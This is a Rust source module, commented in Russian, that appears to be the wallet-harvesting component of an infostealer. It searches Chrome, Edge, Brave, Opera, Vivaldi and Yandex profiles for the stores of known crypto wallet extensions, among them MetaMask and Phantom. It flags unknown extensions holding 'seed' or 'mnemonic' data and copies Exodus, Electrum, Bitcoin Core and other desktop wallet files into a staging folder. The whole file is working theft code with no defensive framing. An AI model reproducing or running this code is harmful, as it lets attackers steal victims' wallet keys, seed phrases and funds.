use crate::sqlite_stealth;
use std::fs;
use std::path::{Path, PathBuf};
use md5::{Md5, Digest};
use crate::crypto::aes_gcm_decrypt;

pub fn collect(base: &PathBuf) -> String {
    let mut out = String::new();
    out.push_str(&collect_extension_wallets(base));
    out.push_str(&collect_desktop_wallets(base));
    out
}

// --- расширения Chrome / Firefox ---

fn collect_extension_wallets(base: &PathBuf) -> String {
    let mut out = String::new();
    let local = dirs::data_local_dir().unwrap_or_default();
    let roots = [
        local.join("Google").join("Chrome").join("User Data"),
        local.join("Microsoft").join("Edge").join("User Data"),
        local.join("BraveSoftware").join("Brave-Browser").join("User Data"),
        dirs::data_dir().unwrap_or_default().join("Opera Software").join("Opera Stable"),
        local.join("Vivaldi").join("User Data"),
        local.join("Yandex").join("YandexBrowser").join("User Data"),
    ];
    for root in roots {
        if !root.exists() { continue; }
        // ищем папки расширений
        let ext_root = root.join("Default").join("Local Extension Settings");
        if ext_root.exists() {
            out.push_str(&scan_ext_dir(&ext_root, &root, base));
        }
        // для всех профилей
        if let Ok(rd) = fs::read_dir(&root) {
            for e in rd.flatten() {
                if e.path().is_dir() {
                    let ls = e.path().join("Local Extension Settings");
                    if ls.exists() && ls != ext_root {
                        out.push_str(&scan_ext_dir(&ls, &root, base));
                    }
                }
            }
        }
    }
    out
}

fn scan_ext_dir(ext_root: &Path, root: &Path, base: &PathBuf) -> String {
    let mut out = String::new();
    // известные ID кошельков
    let wallets = [
        ("nkbihfbeogaeaoehlefnkodbefgpgknn", "MetaMask"),
        ("bfnaelmomeimhlpmgjnjophhpkkoljpa", "Phantom"),
        ("acmacodkjbdgmoleebolmdjonilkdbch", "Rabby"),
        ("egjidjbpglichdcondbcbdnbeeppgdph", "Trust Wallet"),
        ("fhbohimaelbohpjbbldcngcnapndodjp", "Binance"),
        ("hnfanknocfeofbddgcijnmhnfnkdnaad", "Coinbase"),
        ("dlcobpjiigpikoobohmabehhmhfoodbb", "Keplr"),
        ("jiidiaalihmmhddjgbdlkdjdbmmkphnho", "Math Wallet"),
        ("jblndlipeogpafnldhgmapagcccfchpi", "Petra"),
        ("ojihehacnhmjghmkamfpmpijjgpbbacn", "Sui Wallet"),
        ("mcohilncbfahbmgdjkbpemcciiolgcge", "OKX"),
        ("ehpbfhcbfpaepahjhkjbmmambgdbfjlk", "Sui Wallet"),
    ];

    for (id, name) in wallets {
        let ext_dir = ext_root.join(id);
        if !ext_dir.exists() { continue; }
        // копируем LevelDB
        let dest = base.join(format!("wallet_{}_{}.ldb", name, unique_suffix(&ext_dir)));
        if copy_dir_recursive(&ext_dir, &dest).is_ok() {
            out.push_str(&format!("\n[wallet_ext] {name} ({id}) -> {}", dest.display()));
        }
    }
    // неизвестные — сканируем все папки на предмет ключевых слов
    if let Ok(rd) = fs::read_dir(ext_root) {
        for e in rd.flatten() {
            let p = e.path();
            if !p.is_dir() { continue; }
            let name = p.file_name().unwrap().to_string_lossy().to_string();
            if wallets.iter().any(|(id, _)| id == &name) { continue; }
            // heuristic: ищем в LevelDB ключи "vault", "seed", "mnemonic"
            if has_wallet_signature(&p) {
                let dest = base.join(format!("wallet_unknown_{}.ldb", unique_suffix(&p)));
                if copy_dir_recursive(&p, &dest).is_ok() {
                    out.push_str(&format!("\n[wallet_ext?] {name} -> {}", dest.display()));
                }
            }
        }
    }
    out
}

fn has_wallet_signature(dir: &Path) -> bool {
    let targets = ["vault", "seed", "mnemonic", "keystore", "wallet"];
    if let Ok(rd) = fs::read_dir(dir) {
        for e in rd.flatten() {
            let p = e.path();
            if p.is_dir() {
                if has_wallet_signature(&p) { return true; }
            } else if let Ok(data) = fs::read(&p) {
                // ищем ASCII-паттерны
                let lower: Vec<u8> = data.iter().take(4096).map(|b| b.to_ascii_lowercase()).collect();
                for t in targets {
                    if lower.windows(t.len()).any(|w| w == t.as_bytes()) { return true; }
                }
            }
        }
    }
    false
}

fn copy_dir_recursive(src: &Path, dst: &Path) -> std::io::Result<()> {
    fs::create_dir_all(dst)?;
    for e in fs::read_dir(src)?.flatten() {
        let p = e.path();
        let name = p.file_name().unwrap();
        let d = dst.join(name);
        if p.is_dir() {
            copy_dir_recursive(&p, &d)?;
        } else {
            fs::copy(&p, &d)?;
        }
    }
    Ok(())
}

// --- десктопные кошельки ---

fn collect_desktop_wallets(base: &PathBuf) -> String {
    let mut out = String::new();
    let roaming = dirs::data_dir().unwrap_or_default();
    let local = dirs::data_local_dir().unwrap_or_default();

    let desktop: &[(&str, &str, &[&str])] = &[
        ("Exodus",        "exodus.wallet",            &["exodus.wallet", "passphrase"]),
        ("Electrum",      "Electrum",                 &["wallets", "config"]),
        ("Atomic",        "atomic",                   &["Local Storage", "IndexedDB"]),
        ("Coinomi",       "Coinomi",                  &["wallets"]),
        ("Monero",        "Monero",                   &["wallets"]),
        ("Wasabi",        "WalletWasabi",             &["Wallets"]),
        ("Bitcoin Core",  "Bitcoin",                  &["wallets"]),
        ("Litecoin Core", "Litecoin",                 &["wallets"]),
        ("Ethereum",      "Ethereum",                 &["keystore"]),
        ("Binance",       "Binance",                  &["appstore"]),
        ("Trust Wallet",  "Trust Wallet",             &[""]),
    ];

    for (name, sub, rel_paths) in desktop {
        let root = if roaming.join(sub).exists() { roaming.join(sub) } else { local.join(sub) };
        if !root.exists() { continue; }
        for rel in *rel_paths {
            let target = if rel.is_empty() { root.clone() } else { root.join(rel) };
            if target.exists() {
                let dest = base.join(format!("wallet_desktop_{}_{}", name.replace(' ', "_"), unique_suffix(&target)));
                if copy_dir_recursive(&target, &dest).is_ok() {
                    out.push_str(&format!("\n[wallet_desktop] {name} ({rel}) -> {}", dest.display()));
                }
            }
        }
    }
    out
}

fn unique_suffix(p: &Path) -> String {
    let mut h = Md5::new();
    h.update(p.to_string_lossy().as_bytes());
    format!("{:x}", h.finalize())[..8].to_string()
}
